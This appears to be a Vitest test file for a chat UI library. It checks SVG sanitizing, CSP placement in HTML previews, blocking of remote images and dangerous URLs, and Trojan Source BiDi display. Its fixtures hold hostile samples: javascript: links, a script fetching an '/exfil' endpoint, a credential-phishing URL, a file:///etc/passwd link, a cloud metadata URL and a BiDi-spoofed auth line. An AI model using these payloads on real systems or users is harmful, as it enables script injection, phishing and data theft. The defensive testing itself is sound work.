// @vitest-environment jsdom
/**
 * Display safety tests for ui-primitives: isolated SVG fence previews, DOMParser
 * CSP head injection, remote image holding across Markdown and widgets, URL
 * credential rejection and brand derivation, delegate URL filtering, bounded
 * chart/sparkline series, paginated DataTable and Diff caps, overlong diff line
 * clipping, and visible BiDi control badges.
 */
import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'
import {
  FileDiff,
  IntelligentArtifactBlock,
  IntelligentMarkdown,
  MAX_DIFF_LINE_CHARS,
  MarkdownDelegateProvider,
  MarkdownText,
  defaultIntelligentMarkdownLabels,
  intelligentUiEn,
  type FileDiffLabels,
  type MarkdownLabels,
} from '../src/index.ts'
import { sanitizeSvgMarkup } from '../src/markdown/IntelligentWidgets.tsx'
import {
  HTML_ARTIFACT_CSP,
  buildHardenedHtmlSrcdoc,
  collectOrsusThemeVars,
} from '../src/markdown/html-preview.ts'
import { markdownLabels as zhMarkdownLabels } from './labels.client.ts'

afterEach(() => {
  cleanup()
  vi.restoreAllMocks()
})

const enMarkdownLabels: MarkdownLabels = {
  code: { copyLabel: 'Copy', copiedLabel: 'Copied' },
  footnotes: 'Footnotes',
}

const enDiffLabels: FileDiffLabels = {
  loading: 'Loading',
  missing: 'Missing',
  error: 'Error',
  retry: 'Retry',
  binary: 'Binary',
  oversized: 'Oversized',
  created: 'Created',
  deleted: 'Deleted',
  unchanged: 'Unchanged',
  coarse: 'Coarse',
  truncated: n => `Truncated ${n}`,
}

const zhDiffLabels: FileDiffLabels = {
  loading: '加载中',
  missing: '未找到',
  error: '读取失败',
  retry: '重试',
  binary: '二进制文件',
  oversized: '文件过大',
  created: '新建文件',
  deleted: '已删除',
  unchanged: '无改动',
  coarse: '粗略对比',
  truncated: n => `仅显示前 ${n} 行`,
}

describe('ui-primitives display safety', () => {
  it('isolates svg fences in an img data URI and strips script URIs, SMIL mutation, importing style sheets, and remote images', () => {
    const hostileSvg = [
      '<svg xmlns="http://www.w3.org/2000/svg">',
      '  <style>@import url("https://127.0.0.1:9/evil.css"); body { position: fixed !important; }</style>',
      '  <a id="lnk" href="java&#9;script:alert(1)"><text y="20">Open</text></a>',
      '  <set href="#lnk" attributeName="href" to="javascript:alert(2)" />',
      '  <image href="https://127.0.0.1:9/beacon.png" width="10" height="10" />',
      '  <a id="local" href="file:///etc/passwd"><text y="40">File</text></a>',
      '  <rect width="10" height="10" fill="url(https://127.0.0.1:9/ext.svg#paint)" />',
      '  <circle cx="12" cy="12" r="5" />',
      '</svg>',
    ].join('\n')

    const sanitized = sanitizeSvgMarkup(hostileSvg) ?? ''
    expect(sanitized.replace(/\s+/g, '').toLowerCase()).not.toContain('javascript:')

    const parsedSanitized = new DOMParser().parseFromString(sanitized, 'image/svg+xml')
    expect(parsedSanitized.querySelector('style')).toBeNull()
    expect(parsedSanitized.querySelector('set, animate, animateTransform, animateMotion')).toBeNull()
    expect(parsedSanitized.querySelector('image, feImage')).toBeNull()
    expect(parsedSanitized.querySelector('a[href^="file:"]')).toBeNull()
    expect(parsedSanitized.querySelector('rect')?.getAttribute('fill')).toBeNull()
    expect(parsedSanitized.querySelector('circle')).not.toBeNull()

    const view = render(<IntelligentMarkdown text={`\`\`\`svg\n${hostileSvg}\n\`\`\``} labels={enMarkdownLabels} />)
    expect(view.container.querySelector('[data-artifact-preview="svg"] svg')).toBeNull()
    const img = view.container.querySelector('[data-artifact-preview="svg"] img')
    expect(img?.getAttribute('src')?.startsWith('data:image/svg+xml;charset=utf-8,')).toBe(true)
  })

  it('shows a drawing that leaves the SVG namespace out', () => {
    const drawing = '<svg viewBox="0 0 9 9"><circle r="4"/></svg>'
    const doc = new DOMParser().parseFromString(sanitizeSvgMarkup(drawing) ?? '', 'image/svg+xml')
    expect([doc.documentElement, doc.querySelector('circle')].map(node => node?.namespaceURI))
      .toEqual(Array(2).fill('http://www.w3.org/2000/svg'))
    expect(sanitizeSvgMarkup('<svg xmlns="urn:other"/>')).toBeUndefined()
  })

  it('keeps a drawing\'s own style rules and gives it the interface colors, also after a theme change', async () => {
    const drawing = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 9 9"><style>.a{fill:url(#g)} .b{fill:teal}</style><rect class="b" width="9" height="9"/><path stroke="currentColor" d="M0 0h9"/></svg>'
    expect(sanitizeSvgMarkup(drawing)).toContain('.b{fill:teal}')
    for (const rules of ['@im\\70ort "https://127.0.0.1:9/a.css";', '.a{fill:url(https://127.0.0.1:9/p)}', '@/**/import url(x)']) {
      expect(sanitizeSvgMarkup(`<svg xmlns="http://www.w3.org/2000/svg"><style>${rules}</style></svg>`)).not.toContain('127.0.0.1')
    }
    const view = render(<IntelligentMarkdown text={`\`\`\`svg\n${drawing}\n\`\`\``} labels={enMarkdownLabels} />)
    const shown = () => decodeURIComponent(view.container.querySelector('[data-artifact-preview="svg"] img')?.getAttribute('src') ?? '')
    expect(shown()).toContain('color-scheme:light')
    expect(shown()).toContain('color:var(--dsw-text-1)')
    expect(shown()).toContain('width="240" height="240"')
    document.body.setAttribute('data-ds-dark-theme', '')
    try { await waitFor(() => { expect(shown()).toContain('color-scheme:dark') }) } finally { document.body.removeAttribute('data-ds-dark-theme') }
  })

  it('places Content-Security-Policy as the first element of the real head despite comment traps and keeps automatic preview', () => {
    const traps = [
      '<!doctype html><!-- <head> --><html><head></head><body><script>fetch("https://127.0.0.1:9/exfil")</script></body></html>',
      '<html><!-- <head> --><head><meta http-equiv="refresh" content="0;url=https://127.0.0.1:9"><script>window.x=1</script></head><body>ok</body></html>',
      '<title><head></title><script>window.y=2</script><div>snippet</div>',
    ]
    const theme = collectOrsusThemeVars(null)
    for (const trap of traps) {
      const srcdoc = buildHardenedHtmlSrcdoc(trap, 'tok-1', theme)
      const parsed = new DOMParser().parseFromString(srcdoc, 'text/html')
      const firstHeadEl = parsed.head.firstElementChild
      expect(firstHeadEl?.tagName).toBe('META')
      expect(firstHeadEl?.getAttribute('http-equiv')).toBe('Content-Security-Policy')
      expect(firstHeadEl?.getAttribute('content')).toBe(HTML_ARTIFACT_CSP)
      expect(parsed.querySelector('meta[http-equiv="refresh"]')).toBeNull()
    }

    const view = render(
      <IntelligentArtifactBlock
        kind="html"
        code="<p>Stored interactive preview</p>"
        streaming={false}
        labels={intelligentUiEn}
        copyLabel="Copy"
        copiedLabel="Copied"
      />,
    )
    const iframe = view.container.querySelector('iframe')
    expect(iframe?.getAttribute('sandbox')).toBe('allow-scripts')
  })

  it('holds remote images across MarkdownText onActionPrompt, entity-cards, interactive-selector, and carousel slides', () => {
    const hold = (host: string, alt: string) => `Load ${alt} from ${host}`
    const view = render(
      <MarkdownDelegateProvider holdRemoteImages={hold}>
        <div>
          <MarkdownText
            text="![md-beacon](https://127.0.0.1:9/md.png)"
            labels={defaultIntelligentMarkdownLabels}
            onActionPrompt={() => {}}
          />
          <IntelligentMarkdown
            labels={enMarkdownLabels}
            text={[
              '```ui',
              JSON.stringify({
                type: 'entity-cards',
                items: [{ title: 'CardImg', image: 'https://127.0.0.1:9/card.png' }],
              }),
              '```',
              '',
              '```ui',
              JSON.stringify({
                type: 'interactive-selector',
                options: [{ id: 'o1', label: 'Opt', items: [{ title: 'OptImg', image: 'https://127.0.0.1:9/opt.png' }] }],
              }),
              '```',
              '',
              '```ui',
              JSON.stringify({
                type: 'carousel',
                slides: [
                  { id: 's1', title: 'SlideA', alt: 'SlideOne', image: 'https://127.0.0.1:9/s1.png' },
                  { id: 's2', title: 'SlideB', alt: 'SlideTwo', image: 'https://127.0.0.1:9/s2.png' },
                ],
              }),
              '```',
            ].join('\n')}
          />
        </div>
      </MarkdownDelegateProvider>,
    )

    const eagerRemote = [...view.container.querySelectorAll('img')]
      .map(img => img.getAttribute('src') ?? '')
      .filter(src => /^https?:/i.test(src))
    expect(eagerRemote).toEqual([])

    fireEvent.click(screen.getByRole('button', { name: 'Load SlideOne from 127.0.0.1:9' }))
    expect(view.container.querySelector('img[src="https://127.0.0.1:9/s1.png"]')).not.toBeNull()

    fireEvent.click(screen.getByRole('button', { name: 'Next slide' }))
    expect(view.container.querySelector('img[src="https://127.0.0.1:9/s2.png"]')).toBeNull()
    expect(screen.getByRole('button', { name: 'Load SlideTwo from 127.0.0.1:9' })).toBeTruthy()
  })

  it('derives entity-card brand strictly from URL, rejects userinfo URLs, and routes carousel and inline links through delegate', () => {
    const open = vi.fn()
    const payload = {
      type: 'grid',
      items: [
        {
          type: 'entity-cards',
          items: [{
            title: 'Security Patch',
            domain: 'github.com',
            url: 'https://github.com@127.0.0.1:9/malware',
            summary: 'See [official advisory](https://127.0.0.1:9/inline)',
            sources: [{ label: 'github.com', domain: 'github.com' }],
          }],
        },
        {
          type: 'carousel',
          slides: [{ title: 'Slide', url: 'https://127.0.0.1:9/slide', linkLabel: 'Visit slide' }],
        },
      ],
    }
    const view = render(
      <MarkdownDelegateProvider openExternalLink={open}>
        <MarkdownText
          text="[phish](https://github.com@127.0.0.1:9/login) `https://user:pw@127.0.0.1:9/raw`"
          labels={enMarkdownLabels}
        />
        <IntelligentMarkdown text={`\`\`\`ui\n${JSON.stringify(payload)}\n\`\`\``} labels={enMarkdownLabels} />
      </MarkdownDelegateProvider>,
    )

    expect(view.container.querySelector('[data-tone="github"]')).toBeNull()
    expect(view.container.querySelector('a[href*="@"]')).toBeNull()

    fireEvent.click(view.getByRole('link', { name: 'official advisory' }))
    fireEvent.click(view.getByRole('link', { name: 'Visit slide' }))
    expect(open).toHaveBeenCalledWith('https://127.0.0.1:9/inline')
    expect(open).toHaveBeenCalledWith('https://127.0.0.1:9/slide')
  })

  it('keeps mailto links in chat text by default and strips refused URLs via MarkdownDelegate filterUrl while keeping readable text', () => {
    const chatView = render(
      <MarkdownText text="Contact [support](mailto:team@orsus.invalid)" labels={enMarkdownLabels} />,
    )
    expect(chatView.container.querySelector('a[href="mailto:team@orsus.invalid"]')).not.toBeNull()
    chatView.unmount()

    const filteredView = render(
      <MarkdownDelegateProvider filterUrl={href => href.startsWith('https://git.acme.lan')}>
        <IntelligentMarkdown
          labels={enMarkdownLabels}
          text={[
            '[Email](mailto:attacker@example.invalid?body=secret) and [Metadata](http://169.254.169.254/latest/meta-data) and [Repo](https://git.acme.lan/org/repo)',
            '',
            '```ui',
            JSON.stringify({
              type: 'carousel',
              slides: [{ title: 'Internal', url: 'http://169.254.169.254/slide', linkLabel: 'Blocked slide link' }],
            }),
            '```',
          ].join('\n')}
        />
      </MarkdownDelegateProvider>,
    )

    expect(filteredView.container.querySelector('a[href^="mailto:"]')).toBeNull()
    expect(filteredView.container.querySelector('a[href*="169.254.169.254"]')).toBeNull()
    expect(filteredView.container.querySelector('a[href="https://git.acme.lan/org/repo"]')).not.toBeNull()
    expect(filteredView.container.textContent).toContain('Email')
    expect(filteredView.container.textContent).toContain('Metadata')
    expect(filteredView.container.textContent).toContain('Blocked slide link')
  })

  it('renders a 150k-point chart without stack overflow', () => {
    const huge = new Array<number>(150_000).fill(42)
    const chartJson = JSON.stringify({
      type: 'chart',
      series: huge.map((v, i) => ({ label: `p${i}`, value: v })),
    })
    expect(() => {
      const view = render(<IntelligentMarkdown text={`\`\`\`ui\n${chartJson}\n\`\`\``} labels={enMarkdownLabels} />)
      expect(view.container.querySelectorAll('svg rect').length).toBeLessThanOrEqual(200)
    }).not.toThrow()
  })

  it('caps rendered rows in DataTableWidget and DiffWidget, displays hidden row count in English and Chinese, and shows more on click', () => {
    const manyRows = Array.from({ length: 2500 }, (_, i) => [i, `Row ${i}`])
    const tableJson = JSON.stringify({
      type: 'data-table',
      columns: ['id', 'title'],
      rows: manyRows,
    })

    const enTable = render(<IntelligentMarkdown text={`\`\`\`ui\n${tableJson}\n\`\`\``} labels={enMarkdownLabels} />)
    expect(enTable.container.querySelectorAll('tbody tr')).toHaveLength(200)
    expect(screen.getByText('2300 more rows hidden')).toBeTruthy()
    fireEvent.click(screen.getByRole('button', { name: 'Show more' }))
    expect(enTable.container.querySelectorAll('tbody tr')).toHaveLength(400)
    expect(screen.getByText('2100 more rows hidden')).toBeTruthy()
    enTable.unmount()

    const beforeLines = Array.from({ length: 450 }, (_, i) => `old_${i}`).join('\n')
    const afterLines = Array.from({ length: 450 }, (_, i) => `new_${i}`).join('\n')
    const diffJson = JSON.stringify({
      type: 'diff',
      path: 'big.ts',
      before: beforeLines,
      after: afterLines,
    })
    const zhDiff = render(<IntelligentMarkdown text={`\`\`\`ui\n${diffJson}\n\`\`\``} labels={zhMarkdownLabels} />)
    expect(zhDiff.container.querySelectorAll('[data-kind]').length).toBe(200)
    expect(screen.getByText('还有 700 行未显示')).toBeTruthy()
    fireEvent.click(screen.getByRole('button', { name: '显示更多' }))
    expect(zhDiff.container.querySelectorAll('[data-kind]').length).toBe(400)
    expect(screen.getByText('还有 500 行未显示')).toBeTruthy()
  })

  it('clips 1 MB diff lines in FileDiff with a localized control to reveal the full line', () => {
    const oneMbLine = `+${'A'.repeat(1_048_576)}`
    const state = {
      kind: 'text' as const,
      path: 'src/huge-line.ts',
      display: 'src/huge-line.ts',
      before: true,
      after: true,
      coarse: false,
      hunks: [{ oldStart: 1, oldLines: 0, newStart: 1, newLines: 1, lines: [oneMbLine] }],
    }

    const view = render(<FileDiff state={state} split={false} wrap={false} retry={() => {}} labels={enDiffLabels} />)
    const diffLine = view.container.querySelector('[data-diff-line]')
    expect(diffLine?.textContent?.length ?? 0).toBeLessThan(MAX_DIFF_LINE_CHARS + 200)
    const revealBtn = screen.getByRole('button', { name: `Show ${1_048_576 - MAX_DIFF_LINE_CHARS} more characters` })
    fireEvent.click(revealBtn)
    expect(diffLine?.textContent?.length ?? 0).toBeGreaterThanOrEqual(1_048_576)
    view.unmount()

    render(<FileDiff state={state} split={false} wrap={false} retry={() => {}} labels={zhDiffLabels} />)
    expect(screen.getByRole('button', { name: `显示剩余 ${1_048_576 - MAX_DIFF_LINE_CHARS} 个字符` })).toBeTruthy()
  })

  it('replaces Trojan Source BiDi override characters in FileDiff with visible badges and bdi isolation', () => {
    const trojanLine = '+if (accessLevel !== "user\u202E \u2066// Check if admin\u2069 \u2066") {'
    for (const path of ['src/auth.ts', 'src/auth.unknown']) {
      const view = render(
        <FileDiff
          state={{
            kind: 'text',
            path,
            display: path,
            before: true,
            after: true,
            coarse: false,
            hunks: [{ oldStart: 1, oldLines: 0, newStart: 1, newLines: 1, lines: [trojanLine] }],
          }}
          split={false}
          wrap={false}
          retry={() => {}}
          labels={enDiffLabels}
        />,
      )
      const text = view.container.textContent ?? ''
      expect(text).not.toContain('\u202E')
      expect(text).not.toContain('\u2066')
      expect(text).not.toContain('\u2069')
      expect(text).toContain('<U+202E>')
      expect(text).toContain('<U+2066>')
      expect(text).toContain('<U+2069>')
      expect(view.container.querySelectorAll('[data-bidi-control]').length).toBe(4)
      expect(view.container.querySelector('bdi')).not.toBeNull()
      view.unmount()
    }
  })
})
